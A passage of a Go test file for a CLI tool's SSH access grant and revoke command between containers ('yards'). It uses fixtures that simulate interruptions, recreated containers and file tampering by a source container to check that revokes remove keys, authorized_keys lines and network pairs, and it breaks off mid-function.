package cli

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"maps"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/Subyard/Subyard/internal/config"
	"github.com/Subyard/Subyard/internal/domain"
	"github.com/Subyard/Subyard/internal/ports"
	"github.com/Subyard/Subyard/internal/testkit"
	"github.com/Subyard/Subyard/internal/yardaccess"
	"github.com/Subyard/Subyard/internal/yardnetwork"
	"github.com/Subyard/Subyard/internal/yardnetwork/yardnetworktest"
)

// grantFixture is an isolated host with the running yards default (the
// target), agents and other. Guest scripts run for real in private roots; a
// login succeeds when OpenSSH's own reading of the source's configuration
// leads to a key, a host key and a network path that the target accepts.
type grantFixture struct {
	*cliFixture
	t     *testing.T
	host  *yardnetworktest.Host
	incus *grantIncus
	guest *grantGuest
	yards map[string]yardnetwork.Yard
}

// grantIncus reports the yards of the network host.
type grantIncus struct {
	*testkit.Incus
	host *yardnetworktest.Host
}

func (incus *grantIncus) observed(project, instance string) *yardnetwork.ObservedYard {
	for index := range incus.host.Snapshot.Yards {
		if yard := &incus.host.Snapshot.Yards[index]; yard.Project == project && yard.Yard.Instance == instance && yard.InstanceFound {
			return yard
		}
	}
	return nil
}

func (incus *grantIncus) Instance(_ context.Context, project, name string) (ports.InstanceInfo, error) {
	if yard := incus.observed(project, name); yard != nil {
		return yard.InstanceInfo, nil
	}
	return ports.InstanceInfo{}, ports.ErrInstanceNotFound
}

func (incus *grantIncus) ListInstances(context.Context) ([]ports.InstanceInfo, error) {
	var instances []ports.InstanceInfo
	for _, yard := range incus.host.Snapshot.Yards {
		if yard.InstanceFound {
			instances = append(instances, yard.InstanceInfo)
		}
	}
	return instances, nil
}

func (incus *grantIncus) ReconcileState(_ context.Context, project, name, _, _, _ string) (ports.ReconcileState, error) {
	state := ports.ReconcileState{HostBridgeConfig: map[string]string{"ipv4.address": "10.80.0.1/24"}}
	if yard := incus.observed(project, name); yard != nil {
		state.ProjectFound, state.InstanceFound, state.Instance, state.ProjectConfig = true, true, yard.InstanceInfo, yard.ProjectConfig
	}
	return state, nil
}

func (incus *grantIncus) SetProjectConfig(_ context.Context, project string, values map[string]string) error {
	for index := range incus.host.Snapshot.Yards {
		if yard := &incus.host.Snapshot.Yards[index]; yard.Project == project {
			before := maps.Clone(yard.ProjectConfig)
			for key, value := range values {
				if value == "" {
					delete(yard.ProjectConfig, key)
				} else {
					yard.ProjectConfig[key] = value
				}
			}
			if !maps.Equal(before, yard.ProjectConfig) {
				yard.ProjectETag += "+"
			}
			return nil
		}
	}
	return errors.New("project not found")
}

type grantGuest struct {
	fixture *grantFixture
	homes   map[string]*testkit.DeveloperGuest // by project
	roots   map[string]string
	// failAt fails the command with this number, before it runs.
	failAt, calls int
}

func (guest *grantGuest) Exec(ctx context.Context, project, name string, request ports.InstanceExecRequest) (ports.InstanceExecResult, error) {
	guest.calls++
	if guest.calls == guest.failAt {
		return ports.InstanceExecResult{}, errors.New("injected interruption")
	}
	yard := guest.fixture.incus.observed(project, name)
	if yard == nil || yard.InstanceInfo.Status != "Running" {
		return ports.InstanceExecResult{}, errors.New("the instance is not running")
	}
	developer := guest.homes[project]
	script := strings.Join(request.Command, " ")
	if strings.Contains(script, "exec ssh ") {
		if err := guest.login(project, request.Command[len(request.Command)-1]); err != nil {
			return ports.InstanceExecResult{ExitCode: 255, Stderr: []byte(err.Error())}, &ports.GuestExitError{Code: 255}
		}
		return ports.InstanceExecResult{}, nil
	}
	if request.Command[0] == "/usr/sbin/runuser" {
		return developer.Exec(ctx, project, name, request)
	}
	request.Command = slices.Clone(request.Command)
	for index, argument := range request.Command {
		if argument == "/etc/ssh" {
			request.Command[index] = guest.roots[project]
		}
		request.Command[index] = strings.ReplaceAll(request.Command[index], "/etc/ssh/ssh_host", guest.roots[project]+"/ssh_host")
	}
	request.Command = append([]string{"/usr/sbin/runuser", "-u", "dev", "--"}, request.Command...)
	return developer.Exec(ctx, project, name, request)
}

func (guest *grantGuest) login(project, alias string) error {
	// Another fixture may have put its own ssh on PATH.
	output, err := exec.Command("/usr/bin/ssh", "-G", "-F", filepath.Join(guest.roots[project], "ssh_config.d/40-subyard-yards.conf"), "--", alias).Output()
	if err != nil {
		return err
	}
	client := map[string]string{}
	for _, line := range strings.Split(string(output), "\n") {
		key, value, _ := strings.Cut(line, " ")
		client[key] = value
	}
	for key, want := range map[string]string{"identitiesonly": "yes", "identityagent": "none", "forwardagent": "no", "stricthostkeychecking": "true"} {
		if client[key] != want {
			return fmt.Errorf("%s is %q", key, client[key])
		}
	}
	policy := guest.fixture.policy()
	source, target := "", yardnetwork.Yard{}
	for _, binding := range policy.Bindings {
		if binding.Yard.Project == project {
			source = binding.Yard.Name
		}
		if binding.IPv4 == client["hostname"] {
			target = binding.Yard
		}
	}
	if target.Name == "" || admission(policy, yardnetwork.Pair{From: source, To: target.Name, Protocol: "tcp", Port: 22}) == "" {
		return errors.New("connection refused")
	}
	known, _ := os.ReadFile(filepath.Join(guest.roots[project], "subyard-yards.known_hosts"))
	hostKey, _ := os.ReadFile(filepath.Join(guest.roots[target.Project], "ssh_host_ed25519_key.pub"))
	if !strings.Contains(string(known), client["hostkeyalias"]+" "+strings.Join(strings.Fields(string(hostKey))[:2], " ")+"\n") {
		return errors.New("host key verification failed")
	}
	public, err := os.ReadFile(strings.Replace(client["identityfile"], "~", guest.homes[project].Home, 1) + ".pub")
	if err != nil {
		return err
	}
	admitted, _ := os.ReadFile(filepath.Join(guest.homes[target.Project].Home, ".ssh/authorized_keys"))
	if !strings.Contains(string(admitted), `from="`+guest.fixture.address(source)+`",`) ||
		!strings.Contains(string(admitted), strings.Join(strings.Fields(string(public))[:2], " ")) {
		return errors.New("permission denied")
	}
	return nil
}

var grantIDs = map[string]string{
	"default": "11111111-1111-4111-8111-111111111111",
	"agents":  "22222222-2222-4222-8222-222222222222",
	"other":   "33333333-3333-4333-8333-333333333333",
}

func newGrantFixture(t *testing.T) *grantFixture {
	t.Helper()
	fixture := &grantFixture{cliFixture: newFixture(t, withCheckoutConfig(), withYards("agents", "other")), t: t,
		yards: map[string]yardnetwork.Yard{}}
	fixture.guest = &grantGuest{fixture: fixture, homes: map[string]*testkit.DeveloperGuest{}, roots: map[string]string{}}
	owner := filepath.Join(fixture.DataHome, "ssh")
	if err := os.MkdirAll(owner, 0o700); err != nil {
		t.Fatal(err)
	}
	generateKey(t, filepath.Join(owner, "id_ed25519"))
	var observed []yardnetwork.ObservedYard
	var yards []yardnetwork.Yard
	for index, name := range []string{"default", "agents", "other"} {
		if name != "default" {
			fixture.Write(filepath.Join(fixture.ConfigHome, "yards", name, "config.env"), fmt.Sprintf("SSH_PORT=%d\n", 2230+index), 0o600)
		}
		if err := config.WriteYardIdentity(fixture.ConfigHome, name, grantIDs[name], config.PersistentFileSnapshot{}); err != nil {
			t.Fatal(err)
		}
		loaded, err := fixture.New(Options{}).loadContext(name)
		if err != nil {
			t.Fatal(err)
		}
		yard := networkYard(loaded.Context)
		fixture.yards[name] = yard
		yards = append(yards, yard)
		markers := map[string]string{"user.subyard.managed": "true", "user.subyard.name": name, domain.YardIDKey: grantIDs[name]}
		observed = append(observed, yardnetwork.ObservedYard{Yard: yard, ProjectFound: true, ProfileFound: true, InstanceFound: true,
			ProjectConfig:  map[string]string{"restricted": "true"},
			ProfileDevices: map[string]map[string]string{"eth0": {"type": "nic", "network": yard.Network, "name": "eth0"}},
			InstanceInfo:   ports.InstanceInfo{Name: yard.Instance, Project: yard.Project, Type: domain.YardContainer, Status: "Running", Config: markers},
			ACL:            yardnetwork.ACL{Name: yardnetwork.ACLName(yard)}})
		fixture.recreateGuest(yard.Project)
	}
	bridge := yards[0].Network
	fixture.host = yardnetworktest.NewHost(yardnetwork.Snapshot{Firewall: "nftables", Yards: observed,
		Networks: map[string]yardnetwork.Network{bridge: {Name: bridge, Type: "bridge", Managed: true,
			Config: map[string]string{"ipv4.address": "10.80.0.1/24"}}}})
	fixture.incus = &grantIncus{Incus: &testkit.Incus{}, host: fixture.host}
	on := true
	fixture.change(yardnetwork.Change{Isolation: &on})
	return fixture
}

func generateKey(t *testing.T, path string) {
	t.Helper()
	if output, err := exec.Command("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", path).CombinedOutput(); err != nil {
		t.Fatalf("ssh-keygen: %v %s", err, output)
	}
}

func (fixture *grantFixture) recreateGuest(project string) {
	fixture.t.Helper()
	root := testkit.TempDir(fixture.t)
	if err := os.Mkdir(filepath.Join(root, "ssh_config.d"), 0o755); err != nil {
		fixture.t.Fatal(err)
	}
	generateKey(fixture.t, filepath.Join(root, "ssh_host_ed25519_key"))
	fixture.guest.roots[project], fixture.guest.homes[project] = root, testkit.NewDeveloperGuest(fixture.t)
}

func (fixture *grantFixture) service() *yardnetwork.Service {
	service := yardnetworktest.Service(fixture.host)
	return &service
}

// change applies a network change as another command would.
func (fixture *grantFixture) change(change yardnetwork.Change) {
	fixture.t.Helper()
	service := fixture.service()
	ids := func() (map[string]string, error) { return grantIDs, nil }
	service.Host = yardnetwork.IDKeyedHost{Host: fixture.host, IDs: ids, Writable: yardnetwork.LocalWritableIDs(ids, fixture.incus)}
	yards := []yardnetwork.Yard{fixture.yards["default"], fixture.yards["agents"], fixture.yards["other"]}
	plan, err := service.Prepare(context.Background(), yards, change)
	if err == nil {
		err = service.Apply(context.Background(), plan)
	}
	if err != nil {
		fixture.t.Fatal(err)
	}
	fixture.host.Events = nil
}

// policy is the saved policy with every yard by its first name.
func (fixture *grantFixture) policy() yardnetwork.Policy {
	stored, err := yardnetwork.IDKeyedHost{Host: fixture.host, IDs: func() (map[string]string, error) { return grantIDs, nil }}.ReadPolicy(context.Background())
	if err != nil {
		fixture.t.Fatal(err)
	}
	return stored.Policy
}

func (fixture *grantFixture) address(name string) string {
	for _, binding := range fixture.policy().Bindings {
		if binding.Yard.Name == name {
			return binding.IPv4
		}
	}
	return ""
}

func (fixture *grantFixture) options() Options {
	return Options{Incus: fixture.incus, Executor: fixture.guest, NetworkPolicy: fixture.service(), Prompt: &testkit.Prompt{}}
}

func (fixture *grantFixture) access(arguments ...string) fixtureRun {
	return fixture.Run(fixture.options(), append([]string{"access"}, arguments...)...)
}

func (fixture *grantFixture) must(arguments ...string) string {
	fixture.t.Helper()
	got := fixture.access(arguments...)
	if got.Code != 0 {
		fixture.t.Fatalf("%v: %d\n%s\n%s", arguments, got.Code, got.Stdout, got.Stderr)
	}
	return got.Stdout
}

func (fixture *grantFixture) read(yard, path string) string {
	contents, err := os.ReadFile(filepath.Join(fixture.guest.homes[fixture.yards[yard].Project].Home, ".ssh", path))
	if err != nil && !errors.Is(err, os.ErrNotExist) {
		fixture.t.Fatal(err)
	}
	return string(contents)
}

func (fixture *grantFixture) status() string {
	fixture.t.Helper()
	var list accessList
	if err := json.Unmarshal([]byte(fixture.must("list", "--json")), &list); err != nil {
		fixture.t.Fatal(err)
	}
	var states []string
	for _, entry := range list.Yards {
		states = append(states, entry.Yard+" "+entry.Status)
	}
	return strings.Join(states, ",")
}

func (fixture *grantFixture) works() bool {
	project := fixture.yards["agents"].Project
	return fixture.guest.login(project, fixture.alias()) == nil
}

func (fixture *grantFixture) alias() string {
	loaded, err := fixture.New(Options{}).loadContext("default")
	if err != nil {
		fixture.t.Fatal(err)
	}
	return loaded.Context.SSHHost
}

// left is everything that a grant leaves behind in the yards and on the host.
func (fixture *grantFixture) left() string {
	project := fixture.yards["agents"].Project
	var found []string
	for _, path := range []string{"ssh_config.d/40-subyard-yards.conf", "subyard-yards.known_hosts"} {
		if _, err := os.Lstat(filepath.Join(fixture.guest.roots[project], path)); err == nil {
			found = append(found, path)
		}
	}
	entries, _ := os.ReadDir(filepath.Join(fixture.guest.homes[project].Home, ".ssh"))
	for _, entry := range entries {
		found = append(found, entry.Name())
	}
	if strings.Contains(fixture.read("default", "authorized_keys"), "subyard-yard-access:") {
		found = append(found, "line")
	}
	for _, pair := range fixture.policy().Pairs {
		found = append(found, pair.From+"->"+pair.To)
	}
	for key := range fixture.host.Snapshot.Yards[0].ProjectConfig {
		if strings.HasPrefix(key, domain.AccessPairKey) {
			found = append(found, "mark")
		}
	}
	return strings.Join(found, ",")
}

const add, yes = "add", "--yes"

func TestYardAccessRoundTrip(t *testing.T) {
	fixture := newGrantFixture(t)
	computer := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ0000000000000000000000000000000000000000000 someone\n"
	home := filepath.Join(fixture.guest.homes[fixture.yards["default"].Project].Home, ".ssh")
	if err := os.Mkdir(home, 0o700); err != nil {
		t.Fatal(err)
	}
	testkit.WriteFile(t, filepath.Join(home, "authorized_keys"), []byte(computer), 0o600)

	output := fixture.must(add, "--from-yard", "agents", yes)
	for _, fact := range []string{"agents -> default tcp/22", "restarts yard default", "key pair", fixture.address("agents"), "ssh " + fixture.alias()} {
		if !strings.Contains(output, fact) {
			t.Errorf("the plan does not show %q:\n%s", fact, output)
		}
	}
	if !fixture.works() || fixture.status() != "agents active" {
		t.Fatalf("no working login; list=%s", fixture.status())
	}
	if want := []string{"stop:default", "start:default"}; !slices.Equal(slices.DeleteFunc(slices.Clone(fixture.host.Events), func(event string) bool {
		return !strings.HasPrefix(event, "st")
	}), want) {
		t.Errorf("events=%v", fixture.host.Events)
	}
	if got := fixture.left(); !strings.Contains(got, "agents->default") || strings.Contains(got, "default->agents") {
		t.Errorf("left=%s", got)
	}
	private := fixture.read("agents", "subyard-"+grantIDs["default"])
	if private == "" || strings.Contains(output, strings.Split(private, "\n")[1]) {
		t.Error("the private key is missing or shown")
	}

	fixture.host.Events = nil
	prompt := &testkit.Prompt{}
	options := fixture.options()
	options.Prompt = prompt
	if got := fixture.Run(options, "access", add, "--from-yard", "agents"); got.Code != 0 || len(fixture.host.Events) != 0 || len(prompt.Requests) != 0 {
		t.Errorf("repeat: %+v events=%v", got, fixture.host.Events)
	}

	output = fixture.must("revoke", "--from-yard", "agents", yes)
	if !strings.Contains(output, "removed for yard agents: its line in yard default, its alias, host key and key pair for yard default, the network pair agents -> default tcp/22\n") ||
		!strings.Contains(output, "keeps TCP port 22 of yard default closed to yard agents") || strings.Contains(output, "stays open") || fixture.left() != "" || fixture.works() {
		t.Errorf("left=%q\n%s", fixture.left(), output)
	}
	if got := fixture.read("default", "authorized_keys"); got != computer {
		t.Errorf("authorized_keys=%q", got)
	}
	if got := fixture.access("revoke", "--from-yard", "agents", yes); got.Code == 0 || !strings.Contains(got.Stderr, "was not let into") {
		t.Errorf("second revoke: %+v", got)
	}
}

// An interruption before any guest command leaves a state that the repeated
// command completes, and a revoke takes back completely.
func TestYardAccessResumesAfterEachInterruption(t *testing.T) {
	commands := func(fixture *grantFixture, arguments ...string) int {
		fixture.guest.calls = 0
		fixture.must(arguments...)
		return fixture.guest.calls
	}
	probe := newGrantFixture(t)
	adds := commands(probe, add, "--from-yard", "agents", yes)
	revokes := commands(probe, "revoke", "--from-yard", "agents", yes)
	for at := 1; at <= adds; at++ {
		t.Run(fmt.Sprintf("add %d", at), func(t *testing.T) {
			t.Parallel()
			fixture := newGrantFixture(t)
			fixture.guest.failAt = at
			fixture.access(add, "--from-yard", "agents", yes) // A wait or a login survives one failure.
			if at%2 == 0 && fixture.left() != "" {
				fixture.must("revoke", "--from-yard", "agents", yes)
				if got := fixture.left(); got != "" {
					t.Errorf("the revoke left %s", got)
				}
				return
			}
			fixture.must(add, "--from-yard", "agents", yes)
			if !fixture.works() || fixture.status() != "agents active" {
				t.Error("the repeat does not converge")
			}
		})
	}
	for at := 1; at <= revokes; at++ {
		t.Run(fmt.Sprintf("revoke %d", at), func(t *testing.T) {
			t.Parallel()
			fixture := newGrantFixture(t)
			fixture.must(add, "--from-yard", "agents", yes)
			fixture.guest.calls, fixture.guest.failAt = 0, at
			result := fixture.access("revoke", "--from-yard", "agents", yes)
			if result.Code != 0 && fixture.left() != "" {
				result.Stdout = fixture.must("revoke", "--from-yard", "agents", yes)
			}
			// A source yard that cannot be read keeps its files, and the result says so.
			if got := fixture.left(); got != "" && !strings.Contains(result.Stdout, "if any, stay there") || strings.Contains(got, "line") || fixture.works() {
				t.Errorf("left %s\n%s", got, result.Stdout)
			}
		})
	}
}

// A network change that failed after it stopped the target is completed by
// the repeated command, and can be taken back instead.
func TestYardAccessResumesAnInterruptedNetworkChange(t *testing.T) {
	for _, verb := range []string{add, "revoke"} {
		fixture := newGrantFixture(t)
		fixture.host.FailACL = true
		if got := fixture.access(add, "--from-yard", "agents", yes); got.Code == 0 || fixture.works() {
			t.Fatalf("the injected failure did not stop add: %+v", got)
		}
		if fixture.host.Snapshot.Yards[0].InstanceInfo.Status == "Running" {
			t.Fatal("the target still runs")
		}
		fixture.must(verb, "--from-yard", "agents", yes)
		if fixture.host.Snapshot.Yards[0].InstanceInfo.Status != "Running" || fixture.works() != (verb == add) || (fixture.left() == "") != (verb == "revoke") {
			t.Errorf("%s: left %s", verb, fixture.left())
		}
	}
}

func TestYardAccessFollowsTheYards(t *testing.T) {
	t.Run("recreated target", func(t *testing.T) {
		fixture := newGrantFixture(t)
		fixture.must(add, "--from-yard", "agents", yes)
		fixture.recreateGuest(fixture.yards["default"].Project)
		if fixture.works() {
			t.Fatal("the recreated target is entered without a repeat")
		}
		fixture.must(add, "--from-yard", "agents", yes)
		if !fixture.works() {
			t.Error("the repeat does not repair")
		}
		fixture.must("revoke", "--from-yard", "agents", yes)
		if got := fixture.left(); got != "" {
			t.Errorf("left %s", got)
		}
	})
	t.Run("recreated source", func(t *testing.T) {
		fixture := newGrantFixture(t)
		fixture.must(add, "--from-yard", "agents", yes)
		fixture.recreateGuest(fixture.yards["agents"].Project)
		fixture.must(add, "--from-yard", "agents", yes)
		if !fixture.works() || strings.Count(fixture.read("default", "authorized_keys"), "subyard-yard-access:") != 1 {
			t.Errorf("authorized_keys=%q", fixture.read("default", "authorized_keys"))
		}
	})
	t.Run("edited line", func(t *testing.T) {
		fixture := newGrantFixture(t)
		fixture.must(add, "--from-yard", "agents", yes)
		path := filepath.Join(fixture.guest.homes[fixture.yards["default"].Project].Home, ".ssh/authorized_keys")
		testkit.WriteFile(t, path, []byte(strings.Replace(fixture.read("default", "authorized_keys"), ",no-port-forwarding", "", 1)), 0o600)
		if got := fixture.status(); got != "agents changed" {
			t.Errorf("status=%s", got)
		}
		fixture.must(add, "--from-yard", "agents", yes)
		if got := fixture.status(); got != "agents active" {
			t.Errorf("status=%s", got)
		}
	})
	t.Run("removed pair", func(t *testing.T) {
		fixture := newGrantFixture(t)
		fixture.must(add, "--from-yard", "agents", yes)
		fixture.change(yardnetwork.Change{Unpair: &yardnetwork.Pair{From: "agents", To: "default", Protocol: "tcp", Port: 22}})
		if got := fixture.status(); got != "agents stale" {
			t.Errorf("status=%s", got)
		}
		fixture.must(add, "--from-yard", "agents", yes)
		if !fixture.works() {
			t.Error("the repeat does not repair")
		}
		fixture.change(yardnetwork.Change{Unpair: &yardnetwork.Pair{From: "agents", To: "default", Protocol: "tcp", Port: 22}})
		if output := fixture.must("revoke", "--from-yard", "agents", yes); fixture.left() != "" || len(fixture.host.Events) != 0 || strings.Contains(output, "which restarts") {
			t.Errorf("revoke without the pair: left %s, events %v\n%s", fixture.left(), fixture.host.Events, output)
		}
	})
}

// A pair or link that somebody else made is used and survives the revoke.
func TestYardAccessDoesNotClaimAnExistingPair(t *testing.T) {
	fixture := newGrantFixture(t)
	fixture.change(yardnetwork.Change{Pair: &yardnetwork.Pair{From: "agents", To: "default", Protocol: "tcp", Port: 22}})
	output := fixture.must(add, "--from-yard", "agents", yes)
	if len(fixture.host.Events) != 0 || !strings.Contains(output, "not claimed") || !fixture.works() {
		t.Errorf("events=%v\n%s", fixture.host.Events, output)
	}
	output = fixture.must("revoke", "--from-yard", "agents", yes)
	if plan, result, _ := strings.Cut(output, "[ ok ]"); !strings.Contains(plan, "stays open to yard agents: a pair admits it; see yard network status") ||
		!strings.Contains(result, "stays open to yard agents: a pair admits it; see yard network status") || strings.Contains(result, "closed to") ||
		!strings.Contains(result, "removed for yard agents: its line in yard default, its alias, host key and key pair for yard default\n") {
		t.Errorf("the revoke hides the open port:\n%s", output)
	}
	if got := fixture.left(); got != "agents->default" {
		t.Errorf("left %s", got)
	}
}

func TestYardAccessRevokeWithoutTheSource(t *testing.T) {
	for _, state := range []string{"stopped", "gone", "unregistered", "gone and unregistered"} {
		t.Run(state, func(t *testing.T) {
			fixture := newGrantFixture(t)
			fixture.must(add, "--from-yard", "agents", yes)
			if state == "stopped" {
				fixture.host.Snapshot.Yards[1].InstanceInfo.Status = "Stopped"
			}
			if strings.Contains(state, "gone") {
				fixture.host.Snapshot.Yards[1].InstanceFound = false
			}
			if state == "gone and unregistered" {
				// Incus is asked for the saved binding, which has only the ID.
				fixture.host.Snapshot.Yards[1].Name = grantIDs["agents"]
			}
			if strings.Contains(state, "unregistered") {
				if err := os.RemoveAll(filepath.Join(fixture.ConfigHome, "yards/agents")); err != nil {
					t.Fatal(err)
				}
				if got := fixture.status(); got != "agents stale" {
					t.Errorf("status=%s", got)
				}
			}
			unknown := strings.Contains(state, "unregistered")
			output := fixture.must("revoke", "--from-yard", "agents", yes)
			if !strings.Contains(output, "[warn]") || !strings.Contains(output, "removed for yard agents: its line in yard default") || fixture.works() ||
				strings.Contains(output, "closed to yard agents") == unknown || strings.Contains(output, "yard agents is not registered on this host") != unknown ||
				strings.Contains(output, "may stay: see yard network status") != unknown {
				t.Errorf("the result does not say what stays:\n%s", output)
			}
			// Without a registration the host does not know whose pair it is.
			if left := fixture.left(); strings.Contains(left, "line") || strings.Contains(left, "->") != unknown || strings.Contains(left, "mark") != unknown {
				t.Errorf("left %s", left)
			}
			if again := fixture.access("revoke", "--from-yard", "agents", yes); again.Code == 0 || strings.Contains(again.Stderr, "no line in yard default names yard agents") != unknown {
				t.Errorf("repeat: %s", again.Stderr)
			}
		})
	}
}

// The ID in a line is the guest's text: it selects no pair, no mark and no
// statement about the network.
func TestYardAccessRevokeTakesNoIDFromTheLine(t *testing.T) {
	for _, registered := range []bool{true, false} {
		fixture := newGrantFixture(t)
		fixture.must(add, "--from-yard", "agents", yes)
		line := strings.Replace(fixture.read("default", "authorized_keys"), grantIDs["agents"], "44444444-4444-4444-8444-444444444444", 1)
		testkit.WriteFile(t, filepath.Join(fixture.ssh("default"), "authorized_keys"), []byte(line), 0o600)
		if !registered {
			if err := os.RemoveAll(filepath.Join(fixture.ConfigHome, "yards/agents")); err != nil {
				t.Fatal(err)
			}
		}
		output, left := fixture.must("revoke", "--from-yard", "agents", yes), fixture.left()
		if strings.Contains(output, "closed to yard agents") != registered || (left == "") != registered || strings.Contains(left, "line") ||
			!registered && (!strings.Contains(left, "->") || !strings.Contains(left, "mark") || !strings.Contains(output, "not registered") || !strings.Contains(output, "yard network status")) {
			t.Errorf("registered %v: left %s\n%s", registered, left, output)
		}
	}
}

// The usual unknown source: its teardown took its pair out of the policy.
func TestYardAccessRevokeAfterTheSourcesTeardown(t *testing.T) {
	fixture := newGrantFixture(t)
	fixture.must(add, "--from-yard", "agents", yes)
	fixture.change(yardnetwork.Change{Unpair: &yardnetwork.Pair{From: "agents", To: "default", Protocol: "tcp", Port: 22}})
	off := false // What the policy says about a yard that the host does not know is no statement about it.
	fixture.change(yardnetwork.Change{Isolation: &off})
	if err := os.RemoveAll(filepath.Join(fixture.ConfigHome, "yards/agents")); err != nil {
		t.Fatal(err)
	}
	output := fixture.must("revoke", "--from-yard", "agents", yes)
	if strings.Contains(fixture.left(), "line") || strings.Contains(output, "stays open") || strings.Contains(output, "closed to") || len(fixture.host.Events) != 0 {
		t.Errorf("left %s events=%v\n%s", fixture.left(), fixture.host.Events, output)
	}
	if got := fixture.access("revoke", "--from-yard", "agents", yes); got.Code == 0 || !strings.Contains(got.Stderr, "no line in yard default names yard agents, which is not registered") {
		t.Errorf("repeat: %+v", got)
	}
}

// A lost ID record is a fault with a repair: the line goes, the command fails.
func TestYardAccessRevokeWithoutTheSourcesID(t *testing.T) {
	fixture := newGrantFixture(t)
	fixture.must(add, "--from-yard", "agents", yes)
	if err := os.Remove(filepath.Join(fixture.ConfigHome, "yards/agents/identity.json")); err != nil {
		t.Fatal(err)
	}
	got := fixture.access("revoke", "--from-yard", "agents", yes)
	if left := fixture.left(); got.Code == 0 || strings.Contains(left, "line") || !strings.Contains(left, "mark") ||
		!strings.Contains(got.Stderr, "run yard -Y agents init") || !strings.Contains(got.Stderr, "then repeat the revoke") || strings.Contains(got.Stdout+got.Stderr, "TCP port 22") {
		t.Errorf("code=%d left %s\n%s%s", got.Code, left, got.Stdout, got.Stderr)
	}
}

func (fixture *grantFixture) ssh(yard string) string {
	return filepath.Join(fixture.guest.homes[fixture.yards[yard].Project].Home, ".ssh")
}

// Trouble that a process of the source yard can make keeps neither the line
// nor the network pair, and is an error until the revoke is complete.
func TestYardAccessRevokeDespiteTheSource(t *testing.T) {
	for name, trouble := range map[string]func(t *testing.T, home string) (repair func()){
		"read-only directory": func(t *testing.T, home string) func() {
			if err := os.Chmod(home, 0o500); err != nil {
				t.Fatal(err)
			}
			return func() { _ = os.Chmod(home, 0o700) }
		},
		"linked key": func(t *testing.T, home string) func() {
			key := filepath.Join(home, "subyard-"+grantIDs["default"])
			if err := errors.Join(os.Rename(key, key+".kept"), os.Symlink(key+".kept", key)); err != nil {
				t.Fatal(err)
			}
			return func() { _ = os.Rename(key+".kept", key) }
		},
	} {
		t.Run(name, func(t *testing.T) {
			fixture := newGrantFixture(t)
			fixture.must(add, "--from-yard", "agents", yes)
			repair := trouble(t, fixture.ssh("agents"))
			defer repair()
			for try := range 2 {
				got := fixture.access("revoke", "--from-yard", "agents", yes)
				left := fixture.left()
				if got.Code == 0 || !strings.Contains(got.Stderr, "subyard-"+grantIDs["default"]) || strings.Contains(got.Stdout, "[ ok ]") {
					t.Errorf("try %d: code=%d\n%s%s", try, got.Code, got.Stdout, got.Stderr)
				}
				if strings.Contains(left, "line") || strings.Contains(left, "->") || strings.Contains(left, "mark") {
					t.Errorf("try %d left %s", try, left)
				}
			}
			repair()
			fixture.must("revoke", "--from-yard", "agents", yes)
			if left := fixture.left(); left != "" {
				t.Errorf("left %s", left)
			}
		})
	}
}

// The source's agents can also make the target's own file unusable, or hide it.
func TestYardAccessRevokeDespiteTheTargetsFile(t *testing.T) {
	for want, trouble := range map[string]func(file string) (repair func() error, err error){
		"symbolic link": func(file string) (func() error, error) {
			return func() error { return os.Rename(file+".kept", file) }, errors.Join(os.Rename(file, file+".kept"), os.Symlink(file+".kept", file))
		},
		"can open": func(file string) (func() error, error) {
			return func() error { return os.Chmod(filepath.Dir(file), 0o700) }, os.Chmod(filepath.Dir(file), 0)
		},
	} {
		t.Run(want, func(t *testing.T) {
			fixture := newGrantFixture(t)
			fixture.must(add, "--from-yard", "agents", yes)
			repair, err := trouble(filepath.Join(fixture.ssh("default"), "authorized_keys"))
			if err != nil {
				t.Fatal(err)
			}
			got := fixture.access("revoke", "--from-yard", "agents", yes)
			others := []fixtureRun{fixture.access("list"), fixture.access("revoke", "SHA256:"+strings.Repeat("A", 43), yes),
				fixture.access(add, "--key", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ0000000000000000000000000000000000000000000", "--label", "laptop", yes)}
			if err := repair(); err != nil {
				t.Fatal(err)
			}
			if left := fixture.left(); got.Code == 0 || !strings.Contains(got.Stderr, want) || !strings.Contains(got.Stderr, "a line for yard agents stays") || left != "line" {
				t.Errorf("code=%d left %s\n%s%s", got.Code, left, got.Stdout, got.Stderr)
			}
			for _, other := range others {
				if other.Code == 0 || !strings.Contains(other.Stderr, want) {
					t.Errorf("another access command: %+v", other)
				}
			}
			fixture.must("revoke", "--from-yard", "agents", yes)
			if left := fixture.left(); left != "" {
				t.Errorf("left %s", left)
			}
		})
	}
}

// A failed revoke names everything that stays, not only what failed.
func TestYardAccessFailedRevokeNamesTheRest(t *testing.T) {
	fixture := newGrantFixture(t)
	fixture.change(yardnetwork.Change{Pair: &yardnetwork.Pair{From: "agents", To: "default", Protocol: "tcp", Port: 22}})
	fixture.must(add, "--from-yard", "agents", yes)
	file := filepath.Join(fixture.ssh("default"), "authorized_keys")
	testkit.WriteFile(t, file, []byte(fixture.read("default", "authorized_keys")+fixture.read("agents", "subyard-"+grantIDs["default"]+".pub")), 0o600)
	fixture.host.Snapshot.Yards[1].InstanceInfo.Status = "Stopped"
	if err := os.Chmod(fixture.ssh("default"), 0o500); err != nil {
		t.Fatal(err)
	}
	got := fixture.access("revoke", "--from-yard", "agents", yes)
	if err := os.Chmod(fixture.ssh("default"), 0o700); err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"the line in yard default stays", "its key and alias for yard default, if any, stay there", "has the same key", "TCP port 22 of yard default stays open"} {
		if got.Code == 0 || !strings.Contains(got.Stderr, want) {
			t.Errorf("code=%d, no %q: %s", got.Code, want, got.Stderr)
		}
	}
}

// flippingGuest lets a process in the source yard change its files after each read.
type flippingGuest struct {
	*grantGuest
	flip func()
}

func (guest *flippingGuest) Exec(ctx context.Context, project, name string, request ports.InstanceExecRequest) (ports.InstanceExecResult, error) {
	result, err := guest.grantGuest.Exec(ctx, project, name, request)
	if strings.Contains(strings.Join(request.Command, " "), "ssh-keygen -y") {
		guest.flip()
	}
	return result, err
}

func TestYardAccessStaleRevokeNamesTheWayOut(t *testing.T) {
	for _, name := range []string{"", "/subyard-" + grantIDs["default"]} { // the directory, the key
		fixture := newGrantFixture(t)
		fixture.must(add, "--from-yard", "agents", yes)
		path, hidden := fixture.ssh("agents")+name, false
		options := fixture.options()
		options.Executor = &flippingGuest{fixture.guest, func() {
